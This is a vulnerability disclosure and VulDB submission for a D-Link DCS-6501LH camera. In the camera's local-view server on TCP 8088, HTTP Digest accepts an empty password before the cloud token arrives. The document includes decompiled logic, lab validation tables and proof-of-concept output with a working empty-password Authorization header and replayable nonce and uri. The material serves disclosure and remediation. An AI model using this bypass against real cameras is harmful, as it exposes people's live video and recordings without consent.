# [CVE-TBD] D-Link DCS-6501LH V3.03.02 mydlink Local-View Server Accepts HTTP Digest With an Empty Password

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-6501LH
- Version or Commit: V3.03.02
- Vulnerability: Missing Authentication (CWE-306)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An authentication bypass vulnerability was discovered in D-Link DCS-6501LH firmware v3.03.02. The mydlink local-view server of the recording agent rec listens on TCP 8088 as soon as the camera is bound to a mydlink account and serves the live view and the recordings; it is protected by HTTP Digest with a shared secret that another program, the device agent da_adaptor, delivers to rec only after it has signed in to the mydlink cloud. rec does not wait for that token: from its own start until the sign-in message arrives the secret is an empty string, and the Digest check then accepts a response computed for an empty password, so any client on the same network can read the live view (init.mp4, live.m3u8, .ts) and the stored recordings without any credential. The window opens at every start of a bound camera and stays open for as long as the agent does not sign in, for example on a camera without Internet access. The same check never verifies the nonce it issued and computes the digest for the uri field of the Authorization header instead of the requested URI, so one accepted header can be replayed for every path. Reproduction: run python3 poc.py <camera-ip> against a bound camera whose agent has not signed in since rec started; step 0 receives 401 Unauthorized with a Digest challenge, step 1 sends the same request with Digest credentials for an empty password and receives 200 OK with the content of /init_0.mp4, step 2 repeats it with a nonce the server never issued and receives 200 OK again. Proposed CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N (5.3)
```

---

## Technical Disclosure

### Summary

The recording agent `rec` of the mydlink suite runs an HTTP server on TCP 8088 that hands out
the live view and the recordings of the camera. Its HTTP Digest authentication uses one shared
secret for every user name. That secret is a device token which `rec` receives from the device
agent `da_adaptor` after the agent signed in to the mydlink cloud.

The token is a state that another program builds. `rec` starts without it: the watchdog starts
`rec` as soon as the stored registration flag says "bound", and `rec` binds its port at once.
Until the token arrives the secret is an empty string, and a Digest response for an empty
password is accepted.

### Affected Product and Firmware

- Vendor: D-Link
- Product: DCS-6501LH (hardware revision C1)
- Firmware: **V3.03.02**, the newest version published by D-Link for this model
- Upgrade package `DCS6501LH_REVC_FIRMWARE_303B02.zip`, sha256
  `d30c1451f6593b6c02f8b794303311b988c948975ea075ab00ca26f79c21bf58`
- `/mydlink/rec` inside the mydlink partition of the upgrade package
  (`mydlink.bin`, sha256 `c3044c8cc264f9b8f0ccca4da30cfe0fde66d40f6f6c22e20b573a487222744f`), sha256
  `ac62d684e820c9e54f52717bc089d7b0670e257bda35531772a828ca7c4eb0fb`
  (mydlink agent version `3.6.27-b01`, Ingenic T31, MIPS32r2 little-endian)
- `/mydlink/mydlink_watchdog.sh`, sha256
  `69238539f5692234900fa20bca02a7ee8555dfc789364e8a15092c4b0dde63c8`
- Other firmware versions and other cameras built on the same agent suite were not tested.

### Vulnerability Details and Root Cause

**The credential is filled in by another program.** `rec` keeps the token in a process-local
buffer. Before the device agent has delivered a token the buffer is an empty string (observed
below); this is the only code that fills it:

```c
/* rec 0x00407020  da_peripheral_dev_recv_mda_sign_in  ("da_peripheral.c", line 177) */
if ( !json_object_object_get(msg, "device_token") )
    -> log "device_token not found", error
sub_40E560(token);                 /* 0x0040E560: snprintf(token_buffer, 74, "%s", token) */
```

The message is the `sign_in` of the main device agent. In `da_adaptor` the field holds the
token that `da_dcd_recv_register_device` (0x00429F44) took from the answer of the mydlink
device service.

**The server does not wait for it.** `da_strmsvr_hls_init` (0x004063C0) creates the listener
with a callback that returns whatever the buffer holds:

```c
/* rec 0x00404950 */
char *sub_404950()  { return token_buffer; }
```

**The Digest check.** The first request of a connection goes through `sub_41E408`: if
`sub_429464` returns non-zero, the server answers `401` with
`WWW-Authenticate: Digest realm="default@host.com", nonce="<16 random bytes>"`. Otherwise the
application callback is installed. `sub_429464` (0x00429464):

```c
/* from the Authorization header: username, realm, nonce, uri, response            */
/* from the request line:   method.  The URI of the request line is parsed and never used. */
secret = sub_404950();                                   /* empty until the token arrives */
HA1    = MD5(username ":" realm ":" secret);
HA2    = MD5(method ":" uri_from_header);
accept = strcmp(MD5(HA1 ":" nonce_from_header ":" HA2), response_from_header) == 0;
```

Three defects in one function:

1. an empty secret is a valid password: `HA1 = MD5("user:default@host.com:")`;
2. the nonce the server issued is never compared with the nonce the client presents;
3. the digest covers the `uri` of the header, not the URI of the request line.

After the check, `sub_406164` dispatches on substrings of the URL: `init_0.mp4` and
`init_1.mp4` return `/tmp/init.mp4`, `.ts` / `.m4s` / `.mp4` return recorded segments,
`live.m3u8` the live playlist, `preview` the preview images of events.

### Vulnerable Component / Function / Call Chain

```
[stored state]  [Mydlink] register_st = 1        (written by the provisioning flow of the app)
[aoni_ipc starts] pf_mydlink_init 0x0049799C: device certificate present
                  -> thread mydlink_agent_start_handle 0x0049653C
                  -> system("/mydlink/mydlink_watchdog.sh")
[watchdog]       every 5 s:  if `mdb get register_st` == 1  -> check_alive rec
[rec starts]     da_strmsvr_hls_init 0x004063C0 -> listener on 0.0.0.0:8088     <- before the token exists
[LAN client]     GET /init_0.mp4  +  Authorization: Digest (empty password)
                  sub_41E408 -> sub_429464: secret = "" -> accepted
                  sub_406354 -> sub_406164 -> sub_405564 -> 200 OK, content of /tmp/init.mp4
[later]          da_adaptor signed in -> sign_in message -> sub_40E560: token stored
```

### State Dependency Analysis

| Item | Detail |
|---|---|
| State variable `s` | the device token inside `rec` (Digest secret) |
| Storage | process memory of `rec`, 74 bytes |
| Writer `W` | `da_adaptor` -> `sign_in` message -> `sub_40E560`, after the agent signed in to the cloud |
| Reader `R` | `sub_429464` through `sub_404950`, on the first request of every connection |
| Second state | `register_st`: RAM of `aoni_ipc` and INI `[Mydlink] register_st`; written in two steps (`mdb set register_st 1` stages the value, `mdb apply` stores it); read by the watchdog every 5 s |
| Effect timing | the watchdog starts `rec` on its next loop; `rec` binds the port immediately |
| Gate | `sub_429464` returns 0 |
| Sink | file content of the local-view server |

The order of the two programs is inverted: `rec` (the reader of the token) is started by the
watchdog seconds after boot, `da_adaptor` (the writer) needs the network, the cloud and a
successful sign-in first. On every start of a bound camera the server therefore runs with an
empty secret before the writer has done its work, and it keeps running that way when the
sign-in never happens.

### Why Parameter Constraints Are Insufficient

The INPUT constraint is Digest arithmetic with an empty password. It is not enough:

- on a camera that is not bound there is no listener: the connection is refused (verified 3/3);
- storing the bound state while the camera runs is not enough either: with the value staged
  (`mdb set`) or even stored (`mdb apply`, INI shows `register_st = 1`) the connection is still
  refused, because the watchdog has not read the value and started `rec` yet (verified 3/3);
- only after the watchdog acted does the same request return `200`.

No request parameter has a data flow into `register_st` or into the token buffer.

### Required Operation Sequence

1. **State**: the camera is bound to a mydlink account (`register_st = 1`) and has its device
   certificate; the watchdog starts `rec`.
2. **Effect**: `rec` starts and binds TCP 8088 before the device agent has delivered the token.
3. **Target request**: HTTP `GET /init_0.mp4` with a Digest response for an empty password.

The PoC script sends the target request and prints what the camera answers.

### Counterfactual Validation

Emulated camera, three rounds, started only by the firmware's own boot chain:

| Group | Sequence | Result (3/3) |
|---|---|---|
| A | not bound, request | connection refused |
| C1 | `mdb set register_st 1` (staged, `mdb get` still `0`), request | connection refused |
| C2 | `mdb apply` (stored), request sent at once | connection refused (watchdog not yet there) |
| B | watchdog started `rec`, request with an empty password | `200 OK`, file content returned |
| B control | same instance: no credentials, wrong password, one digit of the response changed | `401` each |
| B nonce | nonce the server never issued, no challenge requested before | `200` |
| B uri | response computed for another `uri` than the request line | `200` |
| D | state and effect present, no request for 30 s | file not read (access time unchanged) |

### Deduplication Record

| Source | Query | Result |
|---|---|---|
| NVD API 2.0 | `DCS-6501LH` | 7 records: CVE-2026-113735, CVE-2026-125079 (credentials), CVE-2026-145890 to 145894 (RTSP server and StreamProxy memory errors). None about the agents, port 8088 or this Digest check |
| NVD API 2.0 | `DCS-6501LH HLS`, `mydlink 8088`, `mydlink HLS playback`, `mydlink rec agent`, `D-Link HLS auth`, `local_liveview`, `D-Link live.m3u8` | 0 records each |
| VulDB (web search) | DCS-6501LH | the same CVEs; nothing about port 8088 |
| GitHub code search | `"da_strmsvr_hls"`, `"localview_port"`, `"rec_check_local_playback_available"` | 0 hits |
| Public documents | community projects on the mydlink LAN protocol (2019 and 2026), a camera forum thread of 2018 | the port and its authentication prompt are known to exist ("you can get a httpd auth invite by trying to connect to port 8088 ... I do not have any password"); no word of an empty password, of the token as the secret, or of the nonce and uri defects |

### Authentication Requirements and Attack Conditions

- The attacker needs no credential: that is the defect.
- Preconditions: (1) the camera is bound to a mydlink account; (2) the device agent has not
  delivered the token since `rec` started - always the case right after a start, and for as
  long as the camera cannot reach the mydlink cloud; (3) the attacker can reach TCP 8088 on the
  camera's network.
- No user interaction is needed once the preconditions hold.

### Proof of Concept and Reproduction

`poc.py` in this directory sends three HTTP GET requests and changes nothing on the camera.

```
python3 poc.py <camera-ip> [port]
```

Output of a run on the emulated camera, first unbound, then bound without a route to the
cloud:

```
=================== state U: register_st=0, certificate present, 8088 0 listener ===================
target: mydlink local-view server, TCP 8088

[step 0] GET /init_0.mp4 without credentials
   no connection: [Errno 111] Connection refused

[result] port closed: the local-view server does not run (camera not bound to a mydlink account, or no device certificate). Nothing is exposed.
exit status of the PoC: 1

=================== state R: register_st=1, certificate present, 8088 1 listener ===================
target: mydlink local-view server, TCP 8088

[step 0] GET /init_0.mp4 without credentials
   HTTP/1.1 401 Unauthorized
   WWW-Authenticate: Digest realm="default@host.com", nonce="2aaa3d19c3b3ce0e30b1b34c18bb3b25"

[step 1] same request, Digest credentials for an empty password
   Authorization: Digest username="anonymous", realm="default@host.com", nonce="2aaa3d19c3b3ce0e30b1b34c18bb3b25", uri="/init_0.mp4", response="0de0b29f36b4bcd619d9e4651351ab55"
   HTTP/1.1 200 OK
   Content-Length: 16
   Content-Type: video/mp2t
   16 bytes of body received

[step 2] same credentials with a nonce that the server never issued
   HTTP/1.1 200 OK

[result] AUTHENTICATION BYPASSED: the server accepted an empty password (HTTP/1.1 200 OK).
         Any client on the LAN can read the live view (init.mp4, live.m3u8, .ts) and the recordings of this camera.
exit status of the PoC: 0
```

### Observed Results and Evidence

The firmware was run in an emulated environment (chroot into the extracted firmware under
`qemu-mipsel-static`; private mount, PID, network, UTS and IPC namespaces on a lab host). The
tested programs `rec` and `mydlink_watchdog.sh` are the shipped files. `aoni_ipc` is the test
copy used for the other findings of this firmware (HAL initialisation and seven stream
accessors stubbed because the lab has no ISP; the addresses above are those of the shipped
`rec`). The camera has no route to the Internet there, so the agent never signs in.

Limit of the emulation: the watchdog also has a memory check (`check_memory`: the size of the
process in pages times the page size, against a limit of 30000 kB for `da_adaptor`, 30000 kB
for `da_fctl` and 10000 kB for `sa`; `rec` is not checked). The emulated processes are far
larger than on the device, so in the bound state the watchdog stops `da_adaptor`, `sa` and
`da_fctl` shortly after starting them. The groups below were therefore observed with `rec`
running and the device agent absent - the state of a camera that cannot reach the cloud.

Round 1 of the counterfactuals (`/tmp/init.mp4` was a 31-byte marker file written by the lab;
the camera's own file is the MP4 init segment of the live view):

```
boot: register_st=0 8088=closed marker='LAB-MARKER-ROUND-1-2d54b17faaa9'
A r1 | state: unbound (register_st=0); request with an empty-password Digest
A r1 | no connection: [Errno 111] Connection refused   (same request without credentials: no connection: [Errno 111] Connection refused)
C1 r1 | state staged through the firmware's own path: mdb set register_st 1 -> '1'; mdb get -> '0' (value staged, not applied)
C1 r1 | no connection: [Errno 111] Connection refused
C2 r1 | effect operation of the firmware: mdb apply -> ''; mdb get -> '1'; INI: register_st = 1
C2 r1 | request sent at once (the watchdog has not read the new value yet)
C2 r1 | no connection: [Errno 111] Connection refused
C->B r1 | 8088 listening after ~20 s (the watchdog read the state and started rec, pid 209385822, /tmp/run/rec.pid=)
D r1 | state + effect, NO request for 30 s: marker atime before 2026-12-12 12:07:23 ; after 2026-12-12 12:07:23
B r1 | request with an empty-password Digest
B r1 | HTTP/1.1 200 OK | Content-Length: 31 | Content-Type: video/mp2t   (same request without credentials: HTTP/1.1 401 Unauthorized | Connection: Keep-Alive)
B r1 |   body:    body (31 bytes): b'LAB-MARKER-ROUND-1-2d54b17faaa9'   marker atime now 2026-12-12 12:08:29
B-ctrl r1 | HTTP/1.1 401 Unauthorized | Content-Length: 0 ; Content-Type: text/plain   (same request without credentials: HTTP/1.1 401 Unauthorized | Connection: Keep-Alive)
B-nonce r1 | HTTP/1.1 200 OK | Content-Length: 31 | Content-Type: video/mp2t
B-uri r1 | HTTP/1.1 200 OK | Content-Length: 31 | Content-Type: video/mp2t
B-bad r1 | HTTP/1.1 401 Unauthorized | Content-Length: 0 ; Content-Type: text/plain   (same request without credentials: HTTP/1.1 401 Unauthorized | Connection: Keep-Alive)
B r1 |   RTSP 554 of the same instance, no credentials:       TEARDOWN -> RTSP/1.0 454 Session Not Found           ;
```

Rounds 2 and 3 gave the same results (markers `LAB-MARKER-ROUND-2-19661e777ef7` and
`LAB-MARKER-ROUND-3-97bac83f2097`). `B-ctrl` used a wrong password, `B-bad` a response with
one hex digit changed. The RTSP line shows that the camera's RTSP server refused the LAN
client on the same instance while the local-view server served it.

Not observable in the emulation: real video (no encoder), and the moment the token arrives
(the agent cannot sign in). In particular it was not observed that a delivered token closes the
window; from the code it does, because the Digest secret then is no longer empty.

### Security Impact

The local-view server hands out video on the LAN without involving the cloud. While its
secret is empty, any device on the same network reads the live view and every stored recording, and the preview images of events, without knowing the
device password or the account: confidentiality of the camera is lost for that time. The
independent nonce and uri defects let a client reuse one accepted `Authorization` header for
every path of the server.

Limits: the window is short on a camera that can reach the mydlink cloud (it starts when `rec`
starts and ends with the agent's first sign-in message) and unlimited on one that cannot. Its
length on an online camera was not measured. The camera must have been bound to an account;
an unbound camera does not run the server.

### CWE and CVSS Vector

- CWE-306: Missing Authentication for Critical Function
- CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N - 5.3 (Medium)

`AC:H` stands for the precondition (the camera is bound and its agent has not signed in since
`rec` started); `C:H` for the live view and recordings the server returns; nothing is changed
on the camera, hence `I:N` and `A:N`.

### Related CVEs / Novelty Analysis

- CVE-2026-125079 (DCS-6501LH): default PIN of the RTSP / ONVIF account. The local-view
  server does not use that account.
- CVE-2026-145890 to CVE-2026-145894 (DCS-6501LH): memory errors in the RTSP server and the
  StreamProxy of the main application. Different program, different root cause.
- CVE-2026-113735 (DCS-6501LH): predictable root password. Unrelated.
- The RTSP authentication bypass of this firmware that depends on a `User-Agent` header is a
  separate finding with another service and another root cause.

### Suggested Remediation

- Do not accept HTTP Digest while the token buffer is empty: refuse connections or answer
  `503` until the device token has been delivered.
- Verify the nonce against the challenges the server issued and make them expire.
- Compute the digest for the URI of the request line and reject a mismatching `uri` field.
- Use a per-device secret that does not depend on the order in which the agents start, for
  example one derived at start from the device certificate.

### Disclosure Status

- Reported to the vendor: yes.
- CVE assigned: no (CVE-TBD).
- Public disclosure: this directory only; no public advisory yet.
